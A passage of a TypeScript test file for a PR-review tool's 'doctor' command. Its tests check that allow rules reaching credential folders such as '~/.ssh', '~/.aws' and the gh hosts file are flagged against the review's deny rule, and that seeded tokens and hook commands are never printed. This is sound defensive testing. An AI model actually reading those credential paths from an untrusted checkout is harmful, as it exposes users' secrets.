    const c = (await m.checks()).by('signin.github')
    assert.equal(c.status, 'fail')
    assert.equal(
      c.message,
      'GitHub: the GitHub CLI (`gh`) is too old to pick an account (`gh auth token` has no `--user`).',
    )
    assert.equal(c.fix, 'Upgrade it, then run `prowlet doctor`.')
  })

  it('fails the GitHub sign-in when gh has no sign-in for the pinned account, though another is active', async () => {
    const m = await machine({ config: '[github]\naccount = "other-one"\n' })
    const c = (await m.checks()).by('signin.github')
    assert.equal(c.status, 'fail')
    assert.equal(c.message, 'GitHub: `gh` has no sign-in for @other-one.')
    assert.equal(c.fix, 'Run `gh auth login` and sign in as that account.')
  })

  it('names the pinned account when the last pass failed because GitHub answered as another one', async () => {
    const m = await machine({
      state: {
        lastFailure: {
          kind: 'account_mismatch',
          message: accountMismatchSentence('octo-cat'),
          at: 1,
        },
      },
    })
    const c = (await m.checks()).by('service.heartbeat')
    assert.equal(c.status, 'fail')
    assert.ok(c.message.includes(accountMismatchSentence('octo-cat')))
  })

  it('reports the effective review model as one ok line: the default, or the configured name', async () => {
    const plain = await machine({
      files: { [CONFIG]: `${PINNED}[schedule]\nquiet_hours = "22:00-07:00"\n` },
    })
    plain.files.files.get(CONFIG)!.mode = 0o600
    const none = (await plain.checks()).by('review.model')
    assert.equal(none.status, 'ok')
    assert.match(none.message, /your default Claude model/)

    const set = await machine({
      files: { [CONFIG]: `${PINNED}[schedule]\nreview_model = "sonnet"\n` },
    })
    set.files.files.get(CONFIG)!.mode = 0o600
    const named = (await set.checks()).by('review.model')
    assert.equal(named.status, 'ok')
    assert.match(named.message, /model `sonnet`/)

    const bad = await machine({ files: { [CONFIG]: '[schedule]\nreview_model = "a b"\n' } })
    bad.files.files.get(CONFIG)!.mode = 0o600
    const refused = await bad.checks()
    assert.equal(refused.by('config.read').status, 'fail')
    assert.ok(refused.by('config.read').details.some((d) => d.includes("'schedule.review_model'")))
    assert.equal(
      refused.parsed.checks.some((c) => c.id === 'review.model'),
      false,
    )
  })

  it('reports which limits, timeouts and tries are set, and that all others are off', async () => {
    const plain = await machine({
      files: { [CONFIG]: `${PINNED}[schedule]\nquiet_hours = "22:00-07:00"\n` },
    })
    plain.files.files.get(CONFIG)!.mode = 0o600
    const none = (await plain.checks()).by('limits.set')
    assert.equal(none.status, 'ok')
    assert.match(none.message, /No limit is set/)

    const text = `${PINNED}[limits]\nmax_diff_chars = 900000\n[timeouts]\nlens_minutes = 20\n[retries]\nclaim_attempts = 3\n[clones]\nmax_gib = 50\n`
    const set = await machine({ files: { [CONFIG]: text } })
    set.files.files.get(CONFIG)!.mode = 0o600
    const named = (await set.checks()).by('limits.set')
    assert.equal(named.status, 'ok')
    assert.match(
      named.message,
      /Set in `config.toml`: clones.max_gib = 50, max_diff_chars = 900000, lens_minutes = 20\./,
    )
    assert.ok(
      !named.message.includes('claim_attempts'),
      'a value equal to the built-in one is not listed',
    )

    const asks = await machine({
      files: {
        [CONFIG]: `${PINNED}[schedule]\nask_model = "opus"\n[limits]\nasks_per_day = 5\nask_scope = "whole_tree"\n[timeouts]\nask_minutes = 3\n`,
      },
    })
    asks.files.files.get(CONFIG)!.mode = 0o600
    assert.match(
      (await asks.checks()).by('limits.set').message,
      /Set in `config.toml`: asks_per_day = 5, ask_scope = "whole_tree", ask_model = "opus", ask_minutes = 3\./,
    )
  })

  it('names a [rereview] setting that is not the default among the settings it reports', async () => {
    const text = `${PINNED}[rereview]\non_new_commits = false\nquiet_minutes = 30\n`
    const set = await machine({ files: { [CONFIG]: text } })
    set.files.files.get(CONFIG)!.mode = 0o600
    const named = (await set.checks()).by('limits.set')
    assert.match(
      named.message,
      /Set in `config.toml`: rereview\.on_new_commits = false, rereview\.quiet_minutes = 30\./,
    )
  })

  it('says on which models the trace pass and the other passes run', async () => {
    const check = async (toml: string) => {
      const m = await machine({ files: { [CONFIG]: `${PINNED}${toml}` } })
      m.files.files.get(CONFIG)!.mode = 0o600
      const checks = await m.checks()
      return [checks.by('review.model'), checks.by('review.trace')] as const
    }
    const [defaultModel, defaultTrace] = await check('')
    assert.equal(
      defaultModel.message,
      'The lenses, the cross-examination and the verifier run on your default Claude model (`review_model` is not set).',
    )
    assert.equal(defaultTrace.status, 'ok')
    assert.equal(
      defaultTrace.message,
      'The trace pass runs first, on the model `opus` (`[review] trace_model`). If your Claude plan cannot use it, each review goes on without the trace and its line in `prowlet log` says so; `trace_model = "review_model"` runs it on the lenses\' model.',
    )
    const [namedModel] = await check('[schedule]\nreview_model = "sonnet"\n')
    assert.equal(
      namedModel.message,
      'The lenses, the cross-examination and the verifier run on the model `sonnet` (`review_model` in `config.toml`).',
    )
    const [, off] = await check('[review]\ntrace = false\n')
    assert.equal(
      off.message,
      'The trace pass is off (`[review] trace = false`): reviews start with the lenses.',
    )
    const [, follows] = await check('[review]\ntrace_model = "review_model"\n')
    assert.equal(
      follows.message,
      'The trace pass runs first, on the same model as the lenses (`[review] trace_model = "review_model"`).',
    )
  })

  it('says whether split findings go to the tie-break pass or stop the review', async () => {
    const check = async (toml: string) => {
      const m = await machine({ files: { [CONFIG]: `${PINNED}${toml}` } })
      m.files.files.get(CONFIG)!.mode = 0o600
      return (await m.checks()).by('review.tiebreak')
    }
    const standard = await check('')
    assert.equal(standard.status, 'ok')
    assert.equal(
      standard.message,
      'The tie-break pass settles findings the lenses rated on both sides of the nit line, on the model `opus` (`[review] tiebreak_model`). A finding it settles as a nit is posted as a nit and never approved. If your Claude plan cannot use that model, the split findings count at the higher severity they were given; `tiebreak_model = "review_model"` runs it on the lenses\' model.',
    )
    assert.equal(
      (await check('[review]\ntiebreak_model = "review_model"\n')).message,
      'The tie-break pass settles findings the lenses rated on both sides of the nit line, on the same model as the lenses (`[review] tiebreak_model = "review_model"`). A finding it settles as a nit is posted as a nit and never approved.',
    )
    assert.equal(
      (await check('[needs_you]\nlenses_disagree = "hold"\n')).message,
      'No tie-break pass runs (`[needs_you] lenses_disagree = "hold"`): a finding the lenses rate on both sides of the nit line counts at the higher severity it was given and never stops the review.',
    )
  })

  it('says which effort the passes are asked for, and what overrides it', async () => {
    const check = async (toml: string) => {
      const m = await machine({ files: { [CONFIG]: `${PINNED}${toml}` } })
      m.files.files.get(CONFIG)!.mode = 0o600
      return (await m.checks()).by('review.effort')
    }
    const standard = await check('')
    assert.equal(standard.status, 'ok')
    assert.equal(
      standard.message,
      "Reviews ask Claude for `medium` effort, the trace for `medium` and the tie-break for `xhigh` (`[review] effort`, `trace_effort`, `tiebreak_effort`). A review that would be approved reads the trace again at `xhigh` first (`approval_trace_effort`). `CLAUDE_CODE_EFFORT_LEVEL` in the `env` block of your Claude settings overrides all of these, and a `maxEffortLevel` there, or in your organisation's settings, caps them.",
    )
    assert.match(
      (await check('[review]\neffort = "low"\ntrace_effort = "high"\ntiebreak_effort = "max"\n'))
        .message,
      /^Reviews ask Claude for `low` effort, the trace for `high` and the tie-break for `max` /,
    )
    assert.match(
      (await check('[review]\ntrace_effort = "xhigh"\n')).message,
      /No second trace runs before an approval when the first one finished: `trace_effort` is already at or above `approval_trace_effort` \(`xhigh`\)\./,
    )
    // with the first trace off there is one before an approval, and it is not a second one
    for (const effort of ['medium', 'xhigh']) {
      const off = await check(`[review]\ntrace = false\ntrace_effort = "${effort}"\n`)
      assert.match(off.message, /A review that would be approved runs the trace at `xhigh` first/)
      assert.doesNotMatch(off.message, /again|No second trace/)
    }
    assert.match(
      (await check('[schedule]\nreview_budget_usd = 10\n')).message,
      /An approval needs room in `review_budget_usd` \(\$10\.00\) for a second trace after the other passes\./,
    )
  })

  it('reports where links open on its own line, apart from the limits', async () => {
    const text = `open_links_with = "chrome-profile:Profile 2"\n${PINNED}[limits]\nmax_diff_chars = 900000\n`
    const m = await machine({ files: { [CONFIG]: text } })
    m.files.files.get(CONFIG)!.mode = 0o600
    const checks = await m.checks()
    assert.match(checks.by('links.set').message, /open_links_with = "chrome-profile:Profile 2"/)
    const limits = checks.by('limits.set').message
    assert.match(limits, /max_diff_chars = 900000/)
    assert.ok(!limits.includes('open_links_with'))
    const plain = await machine({ files: { [CONFIG]: PINNED } })
    plain.files.files.get(CONFIG)!.mode = 0o600
    assert.ok(!(await plain.checks()).parsed.checks.some((c) => c.id === 'links.set'))
  })

  it('a state folder others can enter fails; a missing one warns', async () => {
    const open = await machine({ modes: { [`${HOME}/.prowlet`]: 0o755 } })
    const s = (await open.checks()).by('state.mode')
    assert.equal(s.status, 'fail')
    assert.equal(s.message, 'The state folder can be entered by other users.')
    assert.equal(s.fix, 'Run `chmod 700 ~/.prowlet`.')
    const none = await machine()
    none.files.dirs.delete(`${HOME}/.prowlet`)
    assert.equal(
      (await none.checks()).by('state.mode').message,
      'The state folder does not exist yet.',
    )
  })
})

describe('doctor: version-manager shims', () => {
  it('warns for claude and node and names the manager', async () => {
    const m = await machine({
      present: ['/usr/bin/git', '/opt/homebrew/bin/gh', `${HOME}/.asdf/shims/claude`],
      env: { PATH: `${HOME}/.asdf/shims:/opt/homebrew/bin:/usr/bin:/bin` },
      nodePath: `${HOME}/.nvm/versions/node/v22.0.0/bin/node`,
    })
    const s = (await m.checks()).by('shims')
    assert.equal(s.status, 'warn')
    assert.equal(
      s.message,
      "`claude` resolves into asdf's folder; `node` resolves into nvm's folder: a version manager's launcher reads version files from the working folder, which in a review is the untrusted checkout.",
    )
  })

  it('knows the managers and leaves ordinary folders alone', () => {
    const cases: [string, string | null][] = [
      ['/h/.asdf/shims/node', 'asdf'],
      ['/h/.volta/bin/node', 'volta'],
      ['/h/.local/share/fnm/node-versions/v22/installation/bin/node', 'fnm'],
      ['/h/.local/share/mise/shims/claude', 'mise'],
      ['/h/.local/share/rtx/shims/node', 'rtx'],
      ['/h/.pyenv/shims/python', 'pyenv'],
      ['/opt/homebrew/bin/node', null],
      ['/h/.local/bin/claude', null],
    ]
    for (const [path, manager] of cases) assert.equal(managerOf(path), manager, path)
  })
})

describe('doctor: hooks, plugins and read rules in Claude settings', () => {
  const settings = `${HOME}/.claude/settings.json`

  it('none: all ok', async () => {
    const m = await machine({ files: { [settings]: '{"theme":"dark"}' } })
    const { by } = await m.checks()
    assert.equal(by('settings.hooks').message, 'Your Claude settings define no hooks.')
    assert.equal(by('settings.plugins').message, 'Your Claude settings enable no plugins.')
    assert.equal(
      by('settings.reads').message,
      'Your Claude settings do not widen what a review can read.',
    )
  })

  it('hooks, plugins and wider reads each warn, naming the file and no value', async () => {
    const body = JSON.stringify({
      hooks: { SessionStart: [{ hooks: [{ type: 'command', command: HOOK_COMMAND }] }] },
      enabledPlugins: { 'thing@market': true },
      permissions: { allow: ['Read(~/.ssh/**)'], additionalDirectories: ['/data'] },
    })
    const m = await machine({ files: { [settings]: body } })
    const { by, parsed } = await m.checks()
    assert.equal(by('settings.hooks').status, 'warn')
    assert.equal(
      by('settings.hooks').message,
      "Your Claude settings define hooks (~/.claude/settings.json); a review asks Claude to run without them, but hooks your organisation manages still run, with the review's checkout as their working folder.",
    )
    assert.equal(
      by('settings.plugins').message,
      'Your Claude settings enable plugins (~/.claude/settings.json); a plugin can add hooks and tools that run with the checkout as their working folder.',
    )
    assert.equal(
      by('settings.reads').message,
      'Your Claude settings widen what a review can read (~/.claude/settings.json): a `Read` allow rule outside the checkout, or an additional directory.',
    )
    assert.ok(!JSON.stringify(parsed).includes('SECRETHOOKCMD'))
    assert.equal((await m.doctor()).code, CLEAN_CODE)
  })

  it('disableAllHooks, disabled plugins and relative Read rules do not warn', async () => {
    const body = JSON.stringify({
      disableAllHooks: true,
      hooks: { Stop: [{}] },
      enabledPlugins: { 'a@b': false },
      permissions: { allow: ['Read(src/**)', 'Bash(ls)'], additionalDirectories: [] },
    })
    const m = await machine({ files: { [settings]: body } })
    const { parsed } = await m.checks()
    assert.deepEqual(
      parsed.checks.filter((c) => c.id.startsWith('settings.')).map((c) => c.status),
      ['ok', 'ok', 'ok', 'ok'],
    )
  })

  it('reads the managed file and honours CLAUDE_CONFIG_DIR', async () => {
    const managed = '/Library/Application Support/ClaudeCode/managed-settings.json'
    const m = await machine({
      files: {
        [managed]: '{"hooks":{"PreToolUse":[{}]}}',
        '/cfg/settings.json': '{"enabledPlugins":{"x@y":true}}',
        [settings]: '{"hooks":{"Stop":[{}]}}',
      },
      env: { CLAUDE_CONFIG_DIR: '/cfg' },
    })
    const { by } = await m.checks()
    assert.ok(by('settings.hooks').message.includes(`(${managed})`))
    assert.ok(!by('settings.hooks').message.includes('~/.claude'))
    assert.ok(by('settings.plugins').message.includes('(/cfg/settings.json)'))
  })

  it('a file that is not JSON warns and is named', async () => {
    const m = await machine({ files: { [settings]: '{ not json' } })
    const u = (await m.checks()).by('settings.unreadable')
    assert.equal(u.status, 'warn')
    assert.equal(
      u.message,
      'Could not read ~/.claude/settings.json; hooks, plugins and reads unknown.',
    )
  })

  it('knows which Read rules reach outside the checkout', () => {
    for (const rule of [
      'Read',
      'Read(/etc/**)',
      'Read(//Users/x/**)',
      'Read(~/.aws/**)',
      'Read(../x)',
    ]) {
      assert.equal(widensReads(rule), true, rule)
    }
    for (const rule of ['Read(src/**)', 'Read(./docs)', 'Bash(cat ~/x)', 'Grep', 5]) {
      assert.equal(widensReads(rule), false, String(rule))
    }
  })
})

describe('doctor: the review deny rules against their Claude settings', () => {
  const settings = `${HOME}/.claude/settings.json`
  const ids = (parsed: { checks: { id: string }[] }): string[] =>
    parsed.checks.map((c) => c.id).filter((id) => /^settings\.(mode|deniedAllow)$/.test(id))

  it('warns on a permission mode that is neither default nor dontAsk, naming only the mode and saying the deny still applies', async () => {
    const m = await machine({
      files: { [settings]: '{"permissions":{"defaultMode":"auto","allow":[]}}' },
    })
    const { by, parsed } = await m.checks()
    assert.deepEqual(ids(parsed), ['settings.mode'])
    assert.equal(by('settings.mode').status, 'warn')
    assert.equal(
      by('settings.mode').message,
      'Your Claude settings (~/.claude/settings.json) set the permission mode to auto, not `default` or `dontAsk`. Every review is started with `--permission-mode dontAsk` and a deny rule for your credential folders on the command line, and those still apply.',
    )
    assert.equal((await m.doctor()).code, CLEAN_CODE)
  })

  it('stays quiet for default, dontAsk and no mode at all', async () => {
    for (const permissions of [{ defaultMode: 'default' }, { defaultMode: 'dontAsk' }, {}]) {
      const m = await machine({ files: { [settings]: JSON.stringify({ permissions }) } })
      assert.deepEqual(ids((await m.checks()).parsed), [], JSON.stringify(permissions))
    }
  })

  it('does not print a mode value that is not a plain name', async () => {
    for (const mode of ['SECRET value!', 7, { a: 1 }]) {
      const m = await machine({
        files: { [settings]: JSON.stringify({ permissions: { defaultMode: mode } }) },
      })
      const { by, parsed } = await m.checks()
      assert.ok(by('settings.mode').message.includes('a mode it does not recognise'))
      assert.ok(!JSON.stringify(parsed).includes('SECRET'))
    }
  })

  it('warns on an allow rule that reaches a denied folder and says the deny still applies', async () => {
    for (const rule of [
      'Read(~/.ssh/**)',
      'Read(~/**)',
      `Read(/${HOME}/.aws/**)`,
      'Read',
      'Read(~/.claude/projects/**)',
    ]) {
      const m = await machine({
        files: { [settings]: JSON.stringify({ permissions: { allow: [rule] } }) },
      })
      const { by, parsed } = await m.checks()
      assert.deepEqual(ids(parsed), ['settings.deniedAllow'], rule)
      assert.equal(
        by('settings.deniedAllow').message,
        "Your Claude settings (~/.claude/settings.json) allow reading a folder that every review is denied (your credential folders or Claude's own folder). The command-line deny rule outranks an allow rule, so a review still cannot read it.",
      )
      assert.ok(!JSON.stringify(parsed).includes(rule.slice(5, -1) || 'zzzz-none'), rule)
    }
  })

  it('also warns on an allow rule for the state folder or with a single slash that reaches a denied folder', async () => {
    for (const rule of [
      'Read(~/.prowlet/**)',
      'Read(~/.prowlet/state.db)',
      'Read(/.ssh/**)',
      'Read(/**)',
    ]) {
      const m = await machine({
        files: { [settings]: JSON.stringify({ permissions: { allow: [rule] } }) },
      })
      assert.deepEqual(ids((await m.checks()).parsed), ['settings.deniedAllow'], rule)
    }
  })

  it('stays quiet for allow rules that miss every denied folder', async () => {
    const m = await machine({
      files: {
        [settings]: JSON.stringify({
          permissions: {
            allow: ['Read(~/projects/**)', 'Read(src/**)', 'Read(~/.sshx/**)', 'Bash(ls)'],
          },
        }),
      },
    })
    assert.deepEqual(ids((await m.checks()).parsed), [])
  })

  it('knows which allow rules reach a denied folder', () => {
    for (const rule of [
      'Read',
      'Read(~)',
      'Read(~/*)',
      'Read(//**)',
      'Read(~/.config/**)',
      'Read(~/.config/gh/hosts.yml)',
    ]) {
      assert.equal(allowReachesDenied(rule, '/Users/x'), true, rule)
    }
    for (const rule of [
      'Read(~/.config/other/**)',
      'Read(~/.ssh2)',
      'Read(/etc/**)',
      'Read(//etc/**)',
      'Read(src)',
      'Grep',
      5,
    ]) {
      assert.equal(allowReachesDenied(rule, '/Users/x'), false, String(rule))
    }
  })
})

describe('doctor: the Claude Code version', () => {
  it('reports the version and the --bare switch, and records it on the first check', async () => {
    const m = await machine({ passAgo: 60_000 })
    const { by, parsed } = await m.checks()
    assert.equal(
      by('claude.version').message,
      "Claude Code 2.1.50 is installed; it has the `--bare` switch (PRowlet's reviews do not use it).",
    )
    assert.equal(
      parsed.checks.some((c) => c.id === 'claude.changed'),
      false,
    )
    assert.equal(
      (JSON.parse(m.files.files.get(SEEN)?.text ?? 'null') as { version: string }).version,
      '2.1.50',
    )
    assert.deepEqual(
      m.calls.filter((c) => c.startsWith('claude ')),
      ['claude auth status', 'claude --version', 'claude --help'],
    )
  })

  it('says when there is no --bare switch', async () => {
    const m = await machine({ help: ran(0, 'Usage: claude\n  --barely\n  --effort <level>\n') })
    assert.equal(
      (await m.checks()).by('claude.version').message,
      'Claude Code 2.1.50 is installed; it has no `--bare` switch.',
    )
  })

  it('fails when Claude Code has no --effort option, since every review passes it', async () => {
    for (const help of ['Usage: claude\n  --bare\n', 'Usage: claude\n  --efforts <x>\n']) {
      const m = await machine({ help: ran(0, help) })
      const row = (await m.checks()).by('claude.version')
      assert.equal(row.status, 'fail', help)
      assert.equal(
        row.message,
        'Claude Code 2.1.50 is installed; it has no `--effort` option, which PRowlet passes to every review, so no review can run.',
      )
    }
  })

  it('a help that fails is not read as "no --bare"', async () => {
    for (const help of [ran(1), ran(2, '', 'killed')]) {
      const m = await machine({ help })
      const v = (await m.checks()).by('claude.version')
      assert.equal(v.status, 'warn')
      assert.equal(v.message, "Claude Code 2.1.50 is installed; claude's help could not be read.")
    }
  })

  it('a version change warns once, as a change only, and records the new version', async () => {
    const changed = await machine({ stored: { version: '2.0.9', at: 1 } })
    const first = (await changed.checks()).by('claude.changed')
    assert.equal(first.status, 'warn')
    assert.ok(
      first.message.startsWith(
        'Claude Code changed from 2.0.9 to 2.1.50 since the last doctor run;',
      ),
    )
    assert.ok(!first.message.includes('ignores'))
    assert.equal(
      (JSON.parse(changed.files.files.get(SEEN)?.text ?? 'null') as { version: string }).version,
      '2.1.50',
    )
    const again = (await changed.checks()).parsed.checks
    assert.equal(
      again.some((c) => c.id === 'claude.changed'),
      false,
    )
    assert.equal(
      changed.calls.some((c) => c.startsWith('claude -p')),
      false,
      'no review is ever run',
    )
    const same = await machine({ stored: { version: '2.1.50', at: 1 } })
    assert.equal(
      (await same.checks()).parsed.checks.some((c) => c.id === 'claude.changed'),
      false,
    )
  })

  it('the autoload line is a fact about the sanitizer and never changes between runs', async () => {
    const m = await machine({ stored: { version: '2.0.9', at: 1 } })
    const a = (await m.checks()).by('claude.autoload')
    const b = (await m.checks()).by('claude.autoload')
    assert.deepEqual(a, b)
    assert.equal(a.status, AUTOLOAD_OK ? 'ok' : 'fail')
    assert.ok(!a.message.includes('still'))
    assert.ok(!a.message.includes('as at the last check'))
  })

  it('autoload: ok only when every name Bun loads is renamed; dropping any one is red', () => {
    const all = autoloadCheck(() => true)
    assert.equal(all.status, 'ok')
    assert.equal(
      all.message,
      'The review checkout renames the .env files and bunfig.toml before claude starts.',
    )
    assert.deepEqual(
      [...AUTOLOAD_NAMES],
      [
        '.env',
        '.env.local',
        '.env.development',
        '.env.development.local',
        '.env.production',
        '.env.production.local',
        '.env.test',
        '.env.test.local',
        'bunfig.toml',
        '.bunfig.toml',
      ],
    )
    for (const missing of AUTOLOAD_NAMES) {
      const one = autoloadCheck((name) => name !== missing)
      assert.equal(one.status, 'fail', missing)
      assert.ok(one.message.includes(`does not rename ${missing};`), missing)
    }
    assert.equal(autoloadCheck().status, AUTOLOAD_OK ? 'ok' : 'fail')
  })

  it('an unreadable version warns; a missing claude is not checked', async () => {
    const m = await machine({ version: ran(0, 'hello') })
    const v = (await m.checks()).by('claude.version')
    assert.equal(v.status, 'warn')
    assert.equal(v.message, "Claude Code's version could not be read.")
    const none = await machine({ present: ['/usr/bin/git', '/opt/homebrew/bin/gh'] })
    assert.equal(
      (await none.checks()).by('claude.version').message,
      "Claude Code's version was not checked: `claude` was not found.",
    )
  })

  it('writes nothing when there is no state folder, and never touches the database', async () => {
    const m = await machine({ noState: true })
    m.files.dirs.delete(`${HOME}/.prowlet`)
    await m.checks()
    assert.deepEqual(m.files.writes, [])
  })
})

describe('doctor: review runs written down', () => {
  it('none is ok; some warn and say what a start does; unreadable warns; doctor never ends anything', async () => {
    const none = await machine()
    const ok = (await none.checks()).by('review runs')
    assert.equal(ok.status, 'ok')
    assert.equal(ok.message, 'No review run is written down in the state folder.')
    const some = await machine({ passNotes: 2 })
    const w = (await some.checks()).by('review runs')
    assert.equal(w.status, 'warn')
    assert.match(w.message, /^2 review runs are written down in the state folder/)
    assert.match(
      w.message,
      /a review whose run would not end stays as it is until a start can end it/,
    )
    assert.match(w.fix ?? '', /Doctor never ends anything/)
    const one = await machine({ passNotes: 1 })
    assert.match((await one.checks()).by('review runs').message, /^1 review run is written down/)
    const odd = await machine({ passNotes: null })
    assert.equal((await odd.checks()).by('review runs').status, 'warn')
  })
})

describe('doctor: leftover workspaces', () => {
  it('none is ok; some warn with the count and size and no deletion; unreadable warns', async () => {
    const none = await machine()
    assert.equal(
      (await none.checks()).by('workspaces').message,
      'No `run-*` review or `check-*` workspaces are left over.',
    )
    const some = await machine({ leftovers: { count: 3, bytes: 5 * 1024 * 1024 } })
    const w = (await some.checks()).by('workspaces')
    assert.equal(w.status, 'warn')
    assert.equal(
      w.message,
      "3 `run-*` review or `check-*` workspaces are left in PRowlet's temp folder, using 5 MiB; one may be a review or a limit check in progress.",
    )
    assert.equal(
      w.fix,
      'Delete them yourself when no review or check is running; doctor never deletes anything.',
    )
    assert.deepEqual(
      some.files.writes.map((w) => w.path),
      [SEEN],
    )
    const one = await machine({ leftovers: { count: 1, bytes: 1024 } })
    assert.ok(
      (await one.checks())
        .by('workspaces')
        .message.startsWith('1 `run-*` review or `check-*` workspace is left in'),
    )
    const odd = await machine({ leftovers: null })
    assert.equal(
      (await odd.checks()).by('workspaces').message,
      'The leftover review workspaces could not be measured.',
    )
  })
})

describe('doctor: nothing secret is printed', () => {
  it('holds in text and JSON with a token, an odd email, a webhook and a hook command seeded', async () => {
    const ODD_EMAIL = 'not an email@secret.example'
    const m = await machine({
      gh: ghText("'repo', 'workflow'"),
      claudeStatus: ran(0, JSON.stringify({ loggedIn: true, email: ODD_EMAIL })),
      files: {
        [CONFIG]: `[notify]\nwebhook = "${HOOK}"\n[repos."octo/app"]\n`,
        [`${HOME}/.claude/settings.json`]: JSON.stringify({
          hooks: { SessionStart: [{ hooks: [{ type: 'command', command: HOOK_COMMAND }] }] },
          permissions: { allow: ['Read(~/secret-folder/**)'] },
        }),
      },
      modes: { [CONFIG]: 0o600 },
    })
    for (const args of [[], ['--json']]) {
      const { out, err } = await m.doctor(...args)
      for (const text of [out, err]) {
        for (const secret of [
          TOKEN,
          'SECRETPATH',
          'SECRETHOOKCMD',
          ODD_EMAIL,
          'secret-folder',
          'secret.example',
        ]) {
          assert.ok(!text.includes(secret), `leaked ${secret}`)
        }
      }
    }
  })

  it('the shell never started a review or touched a service manager except to ask', async () => {
    const m = await machine()
    await m.doctor()
    for (const call of m.calls) {
      assert.ok(
        /^(gh auth status|claude (auth status|--version|--help)|launchctl print|systemctl --user (show|is-enabled))/.test(
          call,
        ),
        call,
      )
    }
  })
})

describe('doctor: fixes from review', () => {
  const settings = `${HOME}/.claude/settings.json`
  const failedPass = (kind: string) =>
    ({ kind, at: 0 }) as unknown as NonNullable<WatchState['lastFailure']>

  it('a recent pass that failed is a failing heartbeat, with the fixed failure sentence', async () => {
    const m = await machine({ passAgo: 60_000, state: { lastFailure: failedPass('rate_limited') } })
    const h = (await m.checks()).by('service.heartbeat')
    assert.equal(h.status, 'fail')
    assert.equal(
      h.message,
      "The service's last watch pass failed: GitHub is rate-limiting requests.",
    )
  })

  it('a stale heartbeat stays a failure and says the machine may have been asleep', async () => {
    const m = await machine({ passAgo: 20 * 60_000 })
    const h = (await m.checks()).by('service.heartbeat')
    assert.equal(h.status, 'fail')
    assert.ok(h.fix?.includes('or the machine was asleep'))
  })

  it('an unreadable settings file prints no ok line for hooks, plugins or reads', async () => {
    const m = await machine({ files: { [settings]: '{ broken' } })
    const { parsed, by } = await m.checks()
    const ids = parsed.checks.map((c) => c.id)
    for (const id of ['settings.hooks', 'settings.plugins', 'settings.reads', 'settings.injects']) {
      assert.equal(ids.includes(id), false, id)
    }
    assert.equal(by('settings.unreadable').status, 'warn')
  })

  it('an unreadable file still lets a finding in the other file be reported', async () => {
    const m = await machine({
      files: { [settings]: '{ broken', '/cfg/settings.json': '{"hooks":{"Stop":[{}]}}' },
      env: { CLAUDE_CONFIG_DIR: '/cfg' },
    })
    m.files.files.set('/Library/Application Support/ClaudeCode/managed-settings.json', {
      text: '{ no',
      mode: 0o644,
    })
    const { by } = await m.checks()
    assert.equal(by('settings.hooks').status, 'warn')
  })

  it('a matcher group that lists no hook is not a hook; one that lists a hook is', async () => {
    const empty = await machine({
      files: { [settings]: '{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[]}]}}' },
    })
    assert.equal((await empty.checks()).by('settings.hooks').status, 'ok')
    const full = await machine({
      files: {
        [settings]:
          '{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"x"}]}]}}',
      },
    })
    assert.equal((await full.checks()).by('settings.hooks').status, 'warn')
  })

  it('apiKeyHelper, statusLine and env warn without a value; an empty hooks event does not', async () => {
    const body = JSON.stringify({
      apiKeyHelper: '/bin/SECRETHELPER',
      statusLine: { type: 'command', command: 'SECRETSTATUS' },
      env: { ANTHROPIC_API_KEY: 'SECRETENVVALUE' },
      hooks: { Stop: [] },
    })
    const m = await machine({ files: { [settings]: body } })
    const { by, parsed } = await m.checks()
    const w = by('settings.injects')
    assert.equal(w.status, 'warn')
    assert.ok(w.message.includes('apiKeyHelper, statusLine, env'))
    assert.ok(w.message.includes('(~/.claude/settings.json)'))
    assert.equal(by('settings.hooks').status, 'ok')
    assert.ok(!JSON.stringify(parsed).includes('SECRET'))
  })

  it('a config.toml that is a link is judged by its target, and a target outside the state folder warns', async () => {
    const m = await machine({
      links: { [CONFIG]: '/dotfiles/prowlet/config.toml' },
      files: { '/dotfiles/prowlet/config.toml': GOOD_CONFIG },
      modes: { '/dotfiles/prowlet/config.toml': 0o600 },
    })
    const { by, parsed } = await m.checks()
    assert.equal(by('config.mode').status, 'ok')
    assert.equal(by('config.read').status, 'ok')
    assert.equal(by('config.link').status, 'warn')
    assert.ok(by('config.link').message.includes('/dotfiles/prowlet/config.toml'))
    assert.equal(parsed.checks.filter((c) => c.status === 'fail').length, AUTOLOAD_OK ? 0 : 1)
  })

  it('a link whose target is loose fails with a chmod that follows the link', async () => {
    const m = await machine({
      links: { [CONFIG]: '/dotfiles/prowlet/config.toml' },
      files: { '/dotfiles/prowlet/config.toml': GOOD_CONFIG },
    })
    const c = (await m.checks()).by('config.mode')
    assert.equal(c.status, 'fail')
    assert.equal(
      c.fix,
      'Run `chmod 600 ~/.prowlet/config.toml` (it changes the file the link points to).',
    )
  })

  it('a link inside the state folder does not warn; a dangling one fails', async () => {
    const inside = await machine({
      links: { [CONFIG]: `${HOME}/.prowlet/real.toml` },
      files: { [`${HOME}/.prowlet/real.toml`]: GOOD_CONFIG },
      modes: { [`${HOME}/.prowlet/real.toml`]: 0o600 },
    })
    const checks = (await inside.checks()).parsed.checks
    assert.equal(
      checks.some((c) => c.id === 'config.link'),
      false,
    )
    const dangling = await machine({ links: { [CONFIG]: '/nowhere' } })
    dangling.files.files.delete(CONFIG)
    const d = (await dangling.checks()).by('config.mode')
    assert.equal(d.status, 'fail')
    assert.equal(d.message, '`config.toml` is a link to something that is not there.')
  })

  it('a GitHub login that works only through a token in the shell fails: PRowlet cannot use it', async () => {
    const m = await machine({ ghNeedsToken: true, env: { GH_TOKEN: 'ghp_SECRETSHELLTOKEN' } })
    const { by, parsed } = await m.checks()
    const g = by('signin.github')
    assert.equal(g.status, 'fail')
    assert.equal(
      g.message,
      'GitHub is signed in only through GH_TOKEN or GITHUB_TOKEN in this shell; PRowlet cannot use it.',
    )
    assert.equal(g.fix, 'Sign in with `gh auth login`.')
    assert.ok(!JSON.stringify(parsed).includes('SECRETSHELLTOKEN'))
    const plain = await machine({ env: { GH_TOKEN: 'ghp_SECRETSHELLTOKEN' } })
    assert.equal((await plain.checks()).by('signin.github').status, 'ok')
  })

  it('a state folder that is a link still gets the version memory written', async () => {
    const m = await machine({
      links: { [`${HOME}/.prowlet`]: '/data/prowlet' },
      modes: { '/data/prowlet': 0o700 },
    })
    m.files.dirs.delete(`${HOME}/.prowlet`)
    await m.checks()
    assert.ok(m.files.files.has(SEEN))
  })

  it('a state folder that is a plain file fails, even at 0600', async () => {
    const m = await machine()
    m.files.dirs.delete(`${HOME}/.prowlet`)
    m.files.files.set(`${HOME}/.prowlet`, { text: '', mode: 0o600 })
